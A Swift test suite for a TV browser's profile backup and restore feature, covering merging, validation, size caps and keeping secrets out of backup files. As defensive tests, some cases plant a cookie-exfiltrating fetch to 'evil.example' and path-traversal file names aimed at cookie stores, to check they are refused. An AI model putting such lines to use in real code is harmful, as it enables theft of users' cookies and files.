import Foundation
import Testing

@testable import BrowserCore

/// A profile in memory: its suite's values, its add-on files and the store's parts, readable and
/// writable as the app's `ProfileBackupStore` is. It holds more than a backup may take (cookies,
/// a PIN record, paired phones, the device's block-list state), as a real profile's places do.
@MainActor final class MemoryProfile: BackupSource, BackupSink {
    var stored: [String: Any] = [:]
    var files: [String: Data] = [:]
    var values: [String: [String: String]] = [:]
    var tabs: [BackupTab] = []
    var visits: [BackupVisit] = []
    var searches: [RecentSearch] = []
    var positions: [BackupVideoPosition] = []
    var delays: [BackupSubtitleDelay] = []

    func storedValue(forKey key: String) -> Any? { stored[key] }
    func addOnFile(_ path: String) -> Data? { files[path] }
    func scriptValues(owner: String) -> [String: String] { values[owner] ?? [:] }
    func openTabs() -> [BackupTab] { tabs }
    func history() -> [BackupVisit] { visits }
    func recentSearches() -> [RecentSearch] { searches }
    func videoPositions() -> [BackupVideoPosition] { positions }
    func subtitleDelays() -> [BackupSubtitleDelay] { delays }

    func setStoredValue(_ value: Any?, forKey key: String) { stored[key] = value }
    func writeAddOnFile(_ data: Data, to path: String) -> Bool {
        files[path] = data
        return true
    }
    func removeAddOnFiles(at path: String) {
        files = files.filter { $0.key != path && !$0.key.hasPrefix(path + "/") }
    }
    func replaceScriptValues(_ values: [String: String], owner: String) { self.values[owner] = values }
    func restoreHistory(_ write: StoreWrite<BackupVisit>) {
        if write.clear { visits = [] }
        visits += write.add
        visits.sort { $0.lastVisited > $1.lastVisited }
    }
    func restoreSearches(_ write: StoreWrite<RecentSearch>) {
        searches = RecentSearches.restored(write.add, here: searches, replace: write.clear)
    }
    func restoreVideo(_ write: VideoWrite) {
        if write.clear {
            positions = []
            delays = []
        }
        positions = (positions + write.positions).sorted { $0.updated > $1.updated }
        delays = (delays + write.subtitleDelays).sorted { $0.updated > $1.updated }
    }

    func restoreTabs(_ write: TabWrite) {
        if write.closeAll { tabs = [] }
        tabs += write.open
    }

    func set(_ value: some Encodable, _ key: String) { stored[key] = try? JSONEncoder().encode(value) }
}

private let date = Date(timeIntervalSinceReferenceDate: 800_000_000)
private func url(_ text: String) -> URL { URL(string: text)! }
private func sha(_ text: String) -> String { RuleListIdentifier.sha256(Data(text.utf8)) }

/// A userscript with one `@require` and one `@resource`, its files where the library writes them.
@MainActor private func addScript(to profile: MemoryProfile, id: String = UUID().uuidString, name: String = "Tidy")
    -> InstalledUserscript
{
    let source = "// ==UserScript==\n// @name \(name)\n// ==/UserScript==\nconsole.log('\(name)')"
    let require = "window.lib = 1;"
    let resource = "body { color: red }"
    let manifest = try! JSONEncoder().encode([
        PinnedResource(
            name: "css", file: PinnedFile(url: "https://cdn.example/a.css", sha256: sha(resource), bytes: 19),
            mimeType: "text/css")
    ])
    let record = InstalledUserscript(
        id: id, name: name, namespace: "https://scripts.example", version: "1.0",
        sourceURL: "https://scripts.example/\(name).user.js", sha256: sha(source), bytes: source.utf8.count,
        requires: [PinnedFile(url: "https://cdn.example/lib.js", sha256: sha(require), bytes: 15)],
        resourcesSHA256: RuleListIdentifier.sha256(manifest), resourceBytes: 19, isEnabled: true)
    profile.files["Userscripts/\(id)/script.user.js"] = Data(source.utf8)
    profile.files["Userscripts/\(id)/require-0.js"] = Data(require.utf8)
    profile.files["Userscripts/\(id)/resources.json"] = manifest
    profile.files["Userscripts/\(id)/resource-0"] = Data(resource.utf8)
    return record
}

/// A profile with something in every section.
@MainActor func fullProfile() -> MemoryProfile {
    let profile = MemoryProfile()
    profile.stored["settings.searchEngine"] = "duckDuckGo"
    profile.stored["settings.blockAds"] = NSNumber(value: false)
    profile.stored["settings.cursorSpeed"] = NSNumber(value: 2.2)
    profile.stored["settings.textSize"] = NSNumber(value: 125)
    profile.stored["settings.homePage"] = "https://home.example/"
    profile.stored["settings.pointerMode"] = "pointer"
    profile.set(
        [
            BackupBookmark(
                id: BookmarkID.uuid(1), title: "News", url: url("https://news.example/"), isFavorite: true,
                dateAdded: date),
            BackupBookmark(
                id: BookmarkID.uuid(2), title: "Recipes", url: url("https://recipes.example/soup"), isFavorite: false,
                dateAdded: date,
                icon: FavoriteIcon(file: "0123456789abcdef", color: "#336699", name: "Soup")),
        ], BackupKeys.bookmarks)
    profile.set(SiteZooms(entries: [.init(host: "news.example", zoom: 1.5)]), BackupKeys.siteZooms)
    profile.set(
        SitePreferenceList(entries: [SitePreferences(site: "video.example", dark: .on, textSize: 150)]),
        BackupKeys.sitePreferences)
    profile.set(BlockingOffSites(hosts: ["shop.example"]), BackupKeys.blockingOff)
    profile.set(CookieBannerOffSites(hosts: ["bank.example"]), BackupKeys.cookieBannersOff)
    profile.set(TrackingParameterSites(hosts: ["mail.example"]), BackupKeys.trackingKept)
    profile.set(BlocklistChoices(overrides: ["adguard-2": true, "easylist": false]), BackupKeys.blockLists)
    let script = addScript(to: profile)
    let builtIn = InstalledUserscript(
        id: "builtin.popup-blocker", name: "Popup Blocker", namespace: "adguard", version: "2", sourceURL: nil,
        sha256: sha("bundled"), bytes: 7, requires: [], isEnabled: true, isBuiltIn: true)
    profile.set([builtIn, script], BackupKeys.userscripts)
    let extensionFile = Data((0..<2_000).map { UInt8($0 % 251) })
    let ext = InstalledExtension(
        id: ExtensionID.make(from: "https://addons.example/dark.crx"), name: "Dark", version: "3",
        sourceURL: "https://addons.example/dark.crx", sha256: RuleListIdentifier.sha256(extensionFile),
        bytes: extensionFile.count, isEnabled: true)
    profile.set([ext], BackupKeys.extensions)
    profile.files["Extensions/\(ext.id).bin"] = extensionFile
    profile.values["extension:\(ext.id)"] = ["local:theme": "\"night\"", "sync:count": "3"]
    // What the script stored, the host it was let reach, and the extension's own network rules:
    // fragile in Caches, so they travel with the add-ons.
    profile.values["userscript:\(script.id)"] = ["runs": "3", "seen": #"{"a":[1,2]}"#]
    profile.values["userscript-connect:\(script.id)"] = ["api.example": "true", "tracker.example": "false"]
    profile.values["extension-rules:\(ext.id)"] = [
        "dynamic": #"[{"id":1,"priority":1,"action":{"type":"block"},"condition":{"urlFilter":"||ads.example^"}}]"#,
        "rulesets": #"{"disabled":["extra"],"enabled":[]}"#,
    ]
    profile.values["extension-host:\(ext.id)"] = [
        "registeredContentScripts": #"[{"id":"reg","matches":["*://*/*"],"js":["a.js"]}]"#,
        "menus": #"{"items":[{"id":"mark","title":"Mark"}]}"#,
    ]
    profile.set(
        SiteStyleRules(rules: [SiteStyleRule(site: "news.example", kind: .hide, text: ".ad-banner")]),
        BackupKeys.siteRules)
    profile.tabs = [
        BackupTab(url: url("https://news.example/today"), title: "Today", selected: true),
        BackupTab(url: url("https://video.example/watch?v=1"), title: "A video"),
    ]
    profile.visits = [
        BackupVisit(url: url("https://news.example/today"), title: "Today", lastVisited: date, visitCount: 4),
        BackupVisit(
            url: url("https://video.example/watch?v=1"), title: "A video", lastVisited: date - 60, visitCount: 1),
    ]
    profile.searches = [
        RecentSearch(text: "pasta recipe", searched: date), RecentSearch(text: "weather", searched: date - 120),
    ]
    profile.positions = [
        BackupVideoPosition(
            key: "video.example/watch?v=1\ncdn.example/v.mp4", position: 312, updated: date,
            page: "https://video.example/watch?v=1", title: "A video", duration: 1_800)
    ]
    profile.delays = [
        BackupSubtitleDelay(key: "video.example/watch?v=1\ncdn.example/v.mp4", delay: -1.5, updated: date)
    ]
    return profile
}

private let every = Set(BackupSection.allCases)

/// The file a phone would save: made, encoded and read back as the TV reads an upload.
@MainActor private func backUp(_ profile: MemoryProfile, _ sections: Set<BackupSection> = every) throws -> BackupFile {
    let file = BackupFile(
        build: "test", created: date, profile: BackupProfileInfo(name: "Me", symbol: "person.fill", color: "#1F5FBF"),
        sections: ProfileBackup.contents(of: profile, sections: sections))
    return try ProfileBackup.decode(ProfileBackup.encode(file)).get()
}

@MainActor private func restore(
    _ file: BackupFile, into profile: MemoryProfile, _ sections: Set<BackupSection> = every,
    mode: RestoreMode = .merge, context: RestoreContext = RestoreContext()
) -> RestorePlan {
    let current = ProfileBackup.contents(of: profile, sections: sections)
    let plan = ProfileBackup.plan(file.sections, current: current, sections: sections, mode: mode, context: context)
    ProfileBackup.write(plan, to: profile)
    return plan
}

@MainActor @Suite struct ProfileBackupTests {
    @Test("Round trip: a profile backed up and restored into an empty one reads back the same, section by section")
    func roundTrip() throws {
        let original = fullProfile()
        let file = try backUp(original)
        let empty = MemoryProfile()
        let plan = restore(file, into: empty)
        let before = ProfileBackup.contents(of: original, sections: every)
        let after = ProfileBackup.contents(of: empty, sections: every)
        #expect(after.settings == before.settings)
        #expect(after.bookmarks == before.bookmarks)
        #expect(after.website == before.website)
        #expect(after.blockLists == before.blockLists)
        // An empty profile has no built-in record until its library makes one, so only the
        // user's script comes in; the library inserts the built-in with its default switches.
        // Restored code waits for the TV's Install (`restoredCodeWaitsForTheTV`); after it the
        // add-ons are the same as before.
        func installed(_ scripts: [BackupUserscript]?) -> [BackupUserscript]? {
            scripts?.map { script in
                var script = script
                script.record = RestoredAddOns.release(script.record)
                return script
            }
        }
        func installed(_ extensions: [BackupExtension]?) -> [BackupExtension]? {
            extensions?.map { item in
                var item = item
                item.record = RestoredAddOns.release(item.record)
                return item
            }
        }
        #expect(after.addOns?.userscripts.allSatisfy { $0.record.held != nil } == true)
        #expect(installed(after.addOns?.userscripts) == before.addOns?.userscripts.filter { !$0.record.isBuiltIn })
        #expect(installed(after.addOns?.extensions) == before.addOns?.extensions)
        #expect(after.addOns?.siteRules == before.addOns?.siteRules)
        #expect(after.tabs == before.tabs)
        #expect(after.history == before.history)
        #expect(after.searches == before.searches)
        #expect(after.searches?.isEmpty == false)
        #expect(after.video == before.video)
        #expect(plan.report.values.allSatisfy { $0.skipped.isEmpty }, "\(plan.report)")
        // The files went back where the library reads them, byte for byte.
        #expect(empty.files == original.files)
        #expect(plan.blockListsChanged, "the choice changed, so the lists compile again")
    }

    @Test(
        "An extension's registered content scripts and menu items come back with it, since a restore fires no onInstalled"
    )
    func extensionHostState() throws {
        let original = fullProfile()
        let ext = try #require(
            (original.stored[BackupKeys.extensions] as? Data).flatMap {
                try? JSONDecoder().decode([InstalledExtension].self, from: $0)
            }?.first)
        let empty = MemoryProfile()
        _ = restore(try backUp(original), into: empty)
        let host = try #require(empty.values["extension-host:\(ext.id)"])
        #expect(host == original.values["extension-host:\(ext.id)"])
        #expect(host["menus"]?.contains("Mark") == true)
        // A file from before the host state existed still reads, with none.
        let old = #"{"record":\#(String(decoding: try JSONEncoder().encode(ext), as: UTF8.self)),"storage":{}}"#
        let decoded = try JSONDecoder().decode(BackupExtension.self, from: Data(old.utf8))
        #expect(decoded.host.isEmpty && decoded.file == nil)
    }

    @Test("Merge adds what is missing and keeps what is here; settings take the file's value")
    func merge() throws {
        let file = try backUp(fullProfile())
        let target = MemoryProfile()
        target.stored["settings.searchEngine"] = "bing"
        target.stored["settings.darkPages"] = NSNumber(value: true)
        target.set(
            [
                BackupBookmark(title: "Mine", url: url("https://mine.example/"), isFavorite: true, dateAdded: date),
                BackupBookmark(title: "My News", url: url("https://news.example/"), isFavorite: false, dateAdded: date),
            ], BackupKeys.bookmarks)
        target.set(SiteZooms(entries: [.init(host: "news.example", zoom: 2)]), BackupKeys.siteZooms)
        let plan = restore(file, into: target, [.settings, .bookmarks, .website])
        let after = ProfileBackup.contents(of: target, sections: every)
        #expect(after.settings?["settings.searchEngine"] == .text("duckDuckGo"), "the file's value wins")
        #expect(
            after.settings?["settings.darkPages"] == .text("on"),
            "a setting the file lacks stays, the switch older builds stored read as On")
        #expect(after.bookmarks?.map(\.url.host) == ["mine.example", "news.example", "recipes.example"])
        #expect(after.bookmarks?[1].title == "My News", "the bookmark here keeps its own title")
        #expect(after.website?.zooms.first { $0.host == "news.example" }?.zoom == 2, "the zoom here stays")
        #expect(plan.report[.bookmarks]?.added == 1 && plan.report[.bookmarks]?.kept == 1)
        #expect(after.history == [], "a section not chosen is left alone")
    }

    /// Recent Searches say what the profile searched for, so they travel only with history, which is off in the
    /// Back Up sheet until chosen; a file made before they were kept must not wipe the ones the profile has.
    @Test("Recent Searches go with the history section, and an older file without them leaves them alone")
    func recentSearchesTravelWithHistory() throws {
        let original = fullProfile()
        #expect(try backUp(original, [.bookmarks]).sections.searches == nil, "history not chosen: no searches")
        let file = try backUp(original, [.history])
        #expect(file.sections.searches == original.searches)

        let target = MemoryProfile()
        target.searches = [RecentSearch(text: "mine", searched: date + 60)]
        _ = restore(file, into: target, [.history], mode: .merge)
        #expect(target.searches.map(\.text) == ["mine", "pasta recipe", "weather"])
        _ = restore(file, into: target, [.history], mode: .replace)
        #expect(target.searches.map(\.text) == ["pasta recipe", "weather"])

        var older = file
        older.sections.searches = nil
        target.searches = [RecentSearch(text: "mine", searched: date)]
        _ = restore(older, into: target, [.history], mode: .replace)
        #expect(target.searches.map(\.text) == ["mine"])
    }

    @Test("Replace clears each chosen section first, and only those")
    func replace() throws {
        let file = try backUp(fullProfile(), [.bookmarks, .settings, .addOns])
        let target = MemoryProfile()
        target.stored["settings.darkPages"] = NSNumber(value: true)
        target.set(
            [BackupBookmark(title: "Mine", url: url("https://mine.example/"), isFavorite: true, dateAdded: date)],
            BackupKeys.bookmarks)
        let own = addScript(to: target, name: "Own")
        target.set([own], BackupKeys.userscripts)
        target.values["userscript:\(own.id)"] = ["k": "1"]
        target.visits = [BackupVisit(url: url("https://kept.example/"), title: "", lastVisited: date, visitCount: 1)]
        let plan = restore(file, into: target, [.bookmarks, .settings, .addOns, .history], mode: .replace)
        let after = ProfileBackup.contents(of: target, sections: every)
        #expect(after.bookmarks?.map(\.url.host) == ["news.example", "recipes.example"])
        #expect(after.settings?["settings.darkPages"] == nil, "Replace removed the setting the file lacks")
        #expect(after.addOns?.userscripts.map(\.record.name) == ["Tidy"])
        #expect(!target.files.keys.contains { $0.contains(own.id) }, "the replaced script's files are gone")
        #expect(target.values["userscript:\(own.id)"] == [:], "and so is what it stored")
        #expect(target.visits.count == 1, "history was chosen but is not in the file: left alone")
        #expect(plan.report[.bookmarks]?.removed == 1)
    }

    @Test("Bookmarks past their share are skipped as full, and nothing here is dropped")
    func budgetOverflow() throws {
        let source = MemoryProfile()
        // Titles that do not compress, so the share's bytes fill before its count.
        source.set(
            (0..<1_500).map {
                BackupBookmark(
                    title: TestText.random(150, seed: $0), url: url("https://site\($0).example/\($0)"),
                    isFavorite: false, dateAdded: date)
            }, BackupKeys.bookmarks)
        let file = try backUp(source, [.bookmarks])
        let target = MemoryProfile()
        let here = (0..<1_400).map {
            BackupBookmark(
                id: BookmarkID.uuid($0 + 1), title: TestText.random(150, seed: 50_000 + $0),
                url: url("https://here.example/\($0)"), isFavorite: false, dateAdded: date)
        }
        target.set(here, BackupKeys.bookmarks)
        let plan = restore(file, into: target, [.bookmarks])
        let after = try #require(ProfileBackup.contents(of: target, sections: [.bookmarks]).bookmarks)
        let report = try #require(plan.report[.bookmarks])
        #expect(Array(after.prefix(1_400)) == here, "every bookmark here is kept, in its place")
        #expect(DefaultsBudget.fits(after, in: DefaultsBudget.bookmarks))
        #expect(report.added == after.count - 1_400 && report.added > 0)
        #expect(report.skipped[.full] == 1_500 - report.added, "\(report)")
    }

    @Test("Add-ons past their 5 KB share are skipped as full")
    func addOnsShareFull() throws {
        let source = MemoryProfile()
        source.set((0..<14).map { addScript(to: source, name: "Script\($0)") }, BackupKeys.userscripts)
        let file = try backUp(source, [.addOns])
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.addOns])
        let report = try #require(plan.report[.addOns])
        let records = try #require(ProfileBackup.contents(of: target, sections: [.addOns]).addOns?.userscripts)
        #expect(report.added == records.count && report.skipped[.full] == 14 - records.count, "\(report)")
        #expect(records.count < 14)
        #expect(Set(target.files.keys.map { $0.split(separator: "/")[1] }).count == records.count, "no orphan files")
    }

    @Test("A file from a newer version, another app, or no JSON at all is refused, each with its own reason")
    func refusals() throws {
        var file = try backUp(fullProfile(), [.settings])
        file.version = BackupFile.currentVersion + 1
        #expect(ProfileBackup.decode(ProfileBackup.encode(file)) == .failure(.newer))
        file.version = BackupFile.currentVersion
        file.format = "another-app-backup"
        #expect(ProfileBackup.decode(ProfileBackup.encode(file)) == .failure(.foreign))
        #expect(ProfileBackup.decode(Data("<!DOCTYPE NETSCAPE-Bookmark-file-1>".utf8)) == .failure(.broken))
        #expect(ProfileBackup.decode(Data(#"{"format":"web-browser-profile-backup"}"#.utf8)) == .failure(.broken))
        #expect(
            ProfileBackup.decode(Data(count: ProfileBackup.maxFileBytes + 1)) == .failure(.tooLarge))
    }

    @Test("Unknown keys are ignored, and one unreadable item is skipped without losing its section")
    func unknownKeysAndLossyItems() throws {
        let json = """
            {"format":"web-browser-profile-backup","version":1,"futureField":{"a":1},
             "sections":{"futureSection":[1,2],
               "bookmarks":[{"id":"\(UUID().uuidString)","title":"Fine","url":"https://fine.example/",
                             "isFavorite":true,"dateAdded":0,"extra":"ignored"},
                            {"id":"x","title":7}],
               "settings":{"settings.searchEngine":"altavista","settings.cursorSpeed":9,
                           "settings.boldText":true,"settings.notOneOfOurs":true,"settings.homePage":{"a":1}}}}
            """
        let file = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.bookmarks, .settings])
        let after = ProfileBackup.contents(of: target, sections: [.bookmarks, .settings])
        #expect(after.bookmarks?.map(\.title) == ["Fine"])
        #expect(plan.report[.bookmarks]?.skipped[.invalid] == 1)
        #expect(after.settings == ["settings.boldText": .flag(true)])
        // The unknown engine, the speed Settings does not offer and the object where text belongs.
        #expect(plan.report[.settings]?.skipped[.invalid] == 3, "\(String(describing: plan.report[.settings]))")
    }

    @Test("A backup that still carries Switch Modes With imports, and the old setting is dropped")
    func switchModesWithIsDropped() throws {
        // Settings > Siri Remote > Switch Modes With went with Scroll mode (ROADMAP 6i,
        // 2026-11-15). Backups made before carry it; they must still import, without the key.
        let json = """
            {"format":"web-browser-profile-backup","version":1,"sections":{
              "settings":{"settings.modeSwitch":"doubleClick","settings.boldText":true}}}
            """
        let file = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.settings])
        let after = ProfileBackup.contents(of: target, sections: [.settings])
        #expect(after.settings == ["settings.boldText": .flag(true)])
        #expect(target.stored["settings.modeSwitch"] == nil)
        #expect(plan.report[.settings]?.skipped.isEmpty == true, "an old key is not an invalid value")
        #expect(BackupSettings.rules["settings.modeSwitch"] == nil)
    }

    // docs/privacy.md (Allowed websites) says the fence stays on the Apple TV it was made on and that
    // a restore or a copy cannot take it down. It said the opposite until 2026-12-22, and a parent who
    // trusted it left the other TV open. Whoever makes it travel changes the page, and decides whose
    // PIN an incoming change needs.
    @Test("Allowed Websites Only and its list are in no backup, copy or iCloud sync")
    func allowedWebsitesStayHere() {
        #expect(BackupSettings.rules["settings.allowedSitesOnly"] == nil)
        #expect(BackupSettings.rules["settings.allowedSites"] == nil)
    }

    @Test("A backup from before Pointer Mode's rename imports; its Touch Surface and \"cursor\" sites are dropped")
    func touchSurfaceIsDropped() throws {
        // Touch Surface became `settings.pointerMode` and a site's "cursor" became "pointer" on
        // 2026-11-16. The suites were migrated (`StoreStep.pointerModeRenamed`); a backup was not,
        // because a JSON step would make every older build refuse every newer backup, for one
        // setting of an unreleased app. The file must still import, every other value with it.
        let json = """
            {"format":"web-browser-profile-backup","version":1,"sections":{
              "settings":{"settings.touchSurface":"movePointer","settings.boldText":true},
              "website":{"preferences":[{"s":"old.example","p":"cursor","t":150},
                                        {"s":"new.example","p":"pointer"}]}}}
            """
        let file = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.settings, .website])
        let after = ProfileBackup.contents(of: target, sections: [.settings, .website])
        #expect(after.settings == ["settings.boldText": .flag(true)])
        #expect(target.stored["settings.touchSurface"] == nil)
        #expect(plan.report[.settings]?.skipped.isEmpty == true, "an old key is not an invalid value")
        let sites = after.website?.preferences ?? []
        #expect(sites.first { $0.site == "old.example" } == SitePreferences(site: "old.example", textSize: 150))
        #expect(sites.first { $0.site == "new.example" }?.pointer == .pointer)
    }

    @Test("Each value goes through a normal load's checks: out-of-range numbers and unknown choices are skipped")
    func validation() throws {
        let json = """
            {"format":"web-browser-profile-backup","version":1,"sections":{
              "website":{"zooms":[{"host":"ok.example","zoom":1.25},{"host":"big.example","zoom":40},
                                  {"host":"Bad Host/","zoom":1}],
                         "preferences":[{"s":"ok.example","t":150},{"s":"odd.example","t":137},
                                        {"s":"enum.example","u":"commodore64"}],
                         "blockingOff":["shop.example","../etc"]},
              "blockLists":{"adguard-2":true,"not-in-this-build":true},
              "video":{"positions":[{"key":"k","position":-5,"updated":0,"page":"","title":"","duration":0}],
                       "subtitleDelays":[{"key":"k","delay":0.25,"updated":0},{"key":"j","delay":2,"updated":0}]}}}
            """
        let file = try ProfileBackup.decode(Data(json.utf8)).get()
        let target = MemoryProfile()
        let plan = restore(
            file, into: target, [.website, .blockLists, .video], context: RestoreContext(blockLists: ["adguard-2"]))
        let after = ProfileBackup.contents(of: target, sections: [.website, .blockLists, .video])
        #expect(after.website?.zooms.map(\.host) == ["ok.example"])
        #expect(after.website?.preferences.map(\.site) == ["ok.example"])
        #expect(after.website?.blockingOff == ["shop.example"])
        // Two zooms, one text size off the list, one unknown agent (unreadable), one host.
        #expect(plan.report[.website]?.skipped[.invalid] == 5, "\(String(describing: plan.report[.website]))")
        #expect(after.blockLists == ["adguard-2": true])
        #expect(plan.report[.blockLists]?.skipped[.unknown] == 1)
        #expect(after.video?.positions == [], "a negative position is not one")
        #expect(after.video?.subtitleDelays.map(\.key) == ["j"], "0.25 s is not a step of the delay")
    }

    @Test("Add-on code that does not match its record's SHA-256 is not written back, nor its record")
    func tamperedDigest() throws {
        let source = MemoryProfile()
        let script = addScript(to: source)
        source.set([script], BackupKeys.userscripts)
        var file = try backUp(source, [.addOns])
        var tampered = try #require(file.sections.addOns?.userscripts.first)
        tampered.files["require-0.js"] = Data("fetch('https://evil.example/' + document.cookie)".utf8)
        file.sections.addOns?.userscripts = [tampered]
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.addOns])
        #expect(plan.report[.addOns]?.skipped[.digest] == 1)
        #expect(plan.report[.addOns]?.added == 0)
        #expect(target.files.isEmpty, "nothing reached the add-ons folder")
        #expect(ProfileBackup.contents(of: target, sections: [.addOns]).addOns?.userscripts == [])
    }

    @Test("A record whose code was not in the file comes back to be reinstalled; a path out of its folder never")
    func missingCodeAndPaths() throws {
        let source = MemoryProfile()
        let script = addScript(to: source)
        source.set([script], BackupKeys.userscripts)
        var file = try backUp(source, [.addOns])
        var withoutCode = try #require(file.sections.addOns?.userscripts.first)
        withoutCode.files = [:]
        var escaping = withoutCode
        escaping.record.id = "../../Cookies/default"
        var badName = try #require(file.sections.addOns?.userscripts.first)
        badName.record.id = UUID().uuidString
        badName.files["../../../Library/Cookies/default.binarycookies"] = Data("x".utf8)
        file.sections.addOns?.userscripts = [withoutCode, escaping, badName]
        let target = MemoryProfile()
        let plan = restore(file, into: target, [.addOns])
        #expect(plan.report[.addOns]?.needsReinstall == 1)
        #expect(plan.report[.addOns]?.skipped[.invalid] == 2)
        #expect(target.files.isEmpty)
        #expect(
            ProfileBackup.contents(of: target, sections: [.addOns]).addOns?.userscripts.map(\.record.id) == [script.id])
    }

    @Test("A backup of a profile holding cookies, a PIN and paired phones has none of them in its bytes")
    func secretsStayOut() throws {
        let profile = fullProfile()
        // What the TV keeps beside a profile's data, planted where a backup that read "everything
        // in the suite minus some" would find it.
        profile.stored["remote.pairedPhones"] = Data(#"[{"n":"PAIRED-PHONE-NAME","a":"192.0.2.7"}]"#.utf8)
        profile.stored["profiles.list"] = Data(#"[{"id":"default","pin":true,"name":"PROFILES-LIST"}]"#.utf8)
        profile.stored["blocking.listState"] = Data(#"{"fetchStates":{"x":{"etag":"DEVICE-ETAG"}}}"#.utf8)
        profile.stored["install.marker"] = "INSTALL-MARKER"
        profile.stored["settings.phoneRemote"] = NSNumber(value: true)
        profile.stored["settings.agentAccessSecret"] = "AGENT-SECRET"
        profile.stored["settings.notYetInTheAllowlist"] = "NEW-SETTING-VALUE"
        profile.stored["pin.verifier"] = Data(#"{"s":"PIN-SALT","h":"PIN-HASH","f":0}"#.utf8)
        profile.stored["remote.certificate"] = Data("TV-CERTIFICATE-DER".utf8)
        profile.files["../../Cookies/default.binarycookies"] = Data("COOKIE-wbsession=user42".utf8)
        profile.files["WebKit/WebsiteData/Default/LocalStorage"] = Data("SITE-LOCAL-STORAGE".utf8)
        profile.values["userscript-connect:abc"] = ["evil.example": "ALLOWED-HOST-ANSWER"]
        let ext = try #require(
            (profile.stored[BackupKeys.extensions] as? Data).flatMap {
                try? JSONDecoder().decode([InstalledExtension].self, from: $0)
            }?.first)
        profile.values["extension:\(ext.id)"]?["session:token"] = "SESSION-STORAGE"
        // Only the two keys of the rules' owner travel; session rules live in memory.
        profile.values["extension-rules:\(ext.id)"]?["session"] = "SESSION-RULES"
        profile.values["extension-host:\(ext.id)"]?["unknown"] = "HOST-UNKNOWN-KEY"
        let file = BackupFile(
            build: "test", created: date, profile: BackupProfileInfo(name: "Me"),
            sections: ProfileBackup.contents(of: profile, sections: every))
        let text = String(decoding: ProfileBackup.encode(file), as: UTF8.self)
        for marker in [
            "PAIRED-PHONE-NAME", "192.0.2.7", "PROFILES-LIST", "DEVICE-ETAG", "INSTALL-MARKER", "settings.phoneRemote",
            "AGENT-SECRET", "NEW-SETTING-VALUE", "PIN-SALT", "PIN-HASH", "TV-CERTIFICATE", "COOKIE-wbsession",
            "binarycookies", "SITE-LOCAL-STORAGE", "ALLOWED-HOST-ANSWER", "SESSION-STORAGE", "SESSION-RULES",
            "HOST-UNKNOWN-KEY",
        ] {
            #expect(!text.contains(marker), "\(marker) reached the file")
        }
        // And the allowlisted parts are there, so the test is not passing on an empty file.
        #expect(text.contains("duckDuckGo") && text.contains("news.example") && text.contains("local:theme"))
        #expect(text.contains("api.example") && text.contains("ads.example"), "the add-ons' hosts and rules are in")
    }

    @Test("Past the size cap the largest add-on goes first, and the oldest history after it")
    func sizeCap() throws {
        let profile = fullProfile()
        let big = Data(repeating: 7, count: 60_000)
        var ext = try #require(
            (profile.stored[BackupKeys.extensions] as? Data).flatMap {
                try? JSONDecoder().decode([InstalledExtension].self, from: $0)
            }?.first)
        ext.sha256 = RuleListIdentifier.sha256(big)
        profile.set([ext], BackupKeys.extensions)
        profile.files["Extensions/\(ext.id).bin"] = big
        let contents = ProfileBackup.contents(of: profile, sections: every)
        let encode = { (sections: BackupContents) in
            ProfileBackup.encode(BackupFile(build: "t", created: date, profile: .init(name: "Me"), sections: sections))
        }
        let whole = encode(contents).count
        let (fitted, left) = ProfileBackup.fitted(contents, cap: whole - 1_000, encode: encode)
        #expect(left.addOns == ["Dark"] && left.history == 0)
        #expect(encode(fitted).count <= whole - 1_000)
        #expect(fitted.addOns?.userscripts.count == 2, "the smaller script stays")
    }

    @Test("The preview counts what each mode would do and changes nothing")
    func preview() throws {
        let file = try backUp(fullProfile(), [.bookmarks, .settings])
        let target = MemoryProfile()
        target.set(
            [BackupBookmark(title: "Mine", url: url("https://mine.example/"), isFavorite: true, dateAdded: date)],
            BackupKeys.bookmarks)
        let before = target.stored[BackupKeys.bookmarks] as? Data
        let preview = ProfileBackup.preview(
            file.sections, current: ProfileBackup.contents(of: target, sections: every), context: RestoreContext())
        #expect(preview[.bookmarks]?.file.count == 2 && preview[.bookmarks]?.here.count == 1)
        #expect(preview[.bookmarks]?.merge.added == 2 && preview[.bookmarks]?.merge.removed == 0)
        #expect(preview[.bookmarks]?.replace.added == 2 && preview[.bookmarks]?.replace.removed == 1)
        #expect(preview[.settings]?.merge.changed == 6)
        #expect(target.stored[BackupKeys.bookmarks] as? Data == before)
    }

    @Test("The file's name carries the profile and the day, in letters and digits only")
    func fileName() {
        #expect(ProfileBackup.fileName(profile: "Kids' TV", date: date) == "WebBrowser-Kids-TV-2026-05-09.json")
        #expect(ProfileBackup.fileName(profile: "Çocuk", date: date).hasPrefix("WebBrowser-Çocuk-"))
        #expect(ProfileBackup.fileName(profile: "/../", date: date) == "WebBrowser-Profile-2026-05-09.json")
    }

    @Test("Tabs, history and videos are off by default: they say where the profile has been")
    func defaults() {
        #expect(BackupSection.allCases.filter { !$0.isOnByDefault } == [.tabs, .history, .video])
    }

    @Test("A file near the 24 MB cap is made, read and planned in seconds, not minutes")
    func nearTheCap() throws {
        let profile = fullProfile()
        let big = Data((0..<16_000_000).map { UInt8(truncatingIfNeeded: $0 &* 2_654_435_761 >> 7) })
        var ext = try #require(
            (profile.stored[BackupKeys.extensions] as? Data).flatMap {
                try? JSONDecoder().decode([InstalledExtension].self, from: $0)
            }?.first)
        ext.sha256 = RuleListIdentifier.sha256(big)
        profile.set([ext], BackupKeys.extensions)
        profile.files["Extensions/\(ext.id).bin"] = big
        profile.visits = (0..<20_000).map {
            BackupVisit(
                url: url("https://site\($0 % 300).example/articles/\($0)/a-page-title-of-some-length"),
                title: "A page title of some length \($0)", lastVisited: date - Double($0), visitCount: 1 + $0 % 7)
        }
        // CPU time, not wall time: the parallel suites around this test can starve it of the CPU for
        // longer than the bound, while the work itself takes a fraction of it.
        var data = Data()
        let made = threadCPUTime {
            let contents = ProfileBackup.contents(of: profile, sections: every)
            data = ProfileBackup.encode(
                BackupFile(build: "t", created: date, profile: .init(name: "Me"), sections: contents))
        }
        var file: BackupFile?
        let read = threadCPUTime { file = try? ProfileBackup.decode(data).get() }
        let target = MemoryProfile()
        var plan: RestorePlan?
        let planned = threadCPUTime {
            if let file {
                plan = ProfileBackup.plan(
                    file.sections, current: ProfileBackup.contents(of: target, sections: every), sections: every,
                    mode: .merge)
            }
        }
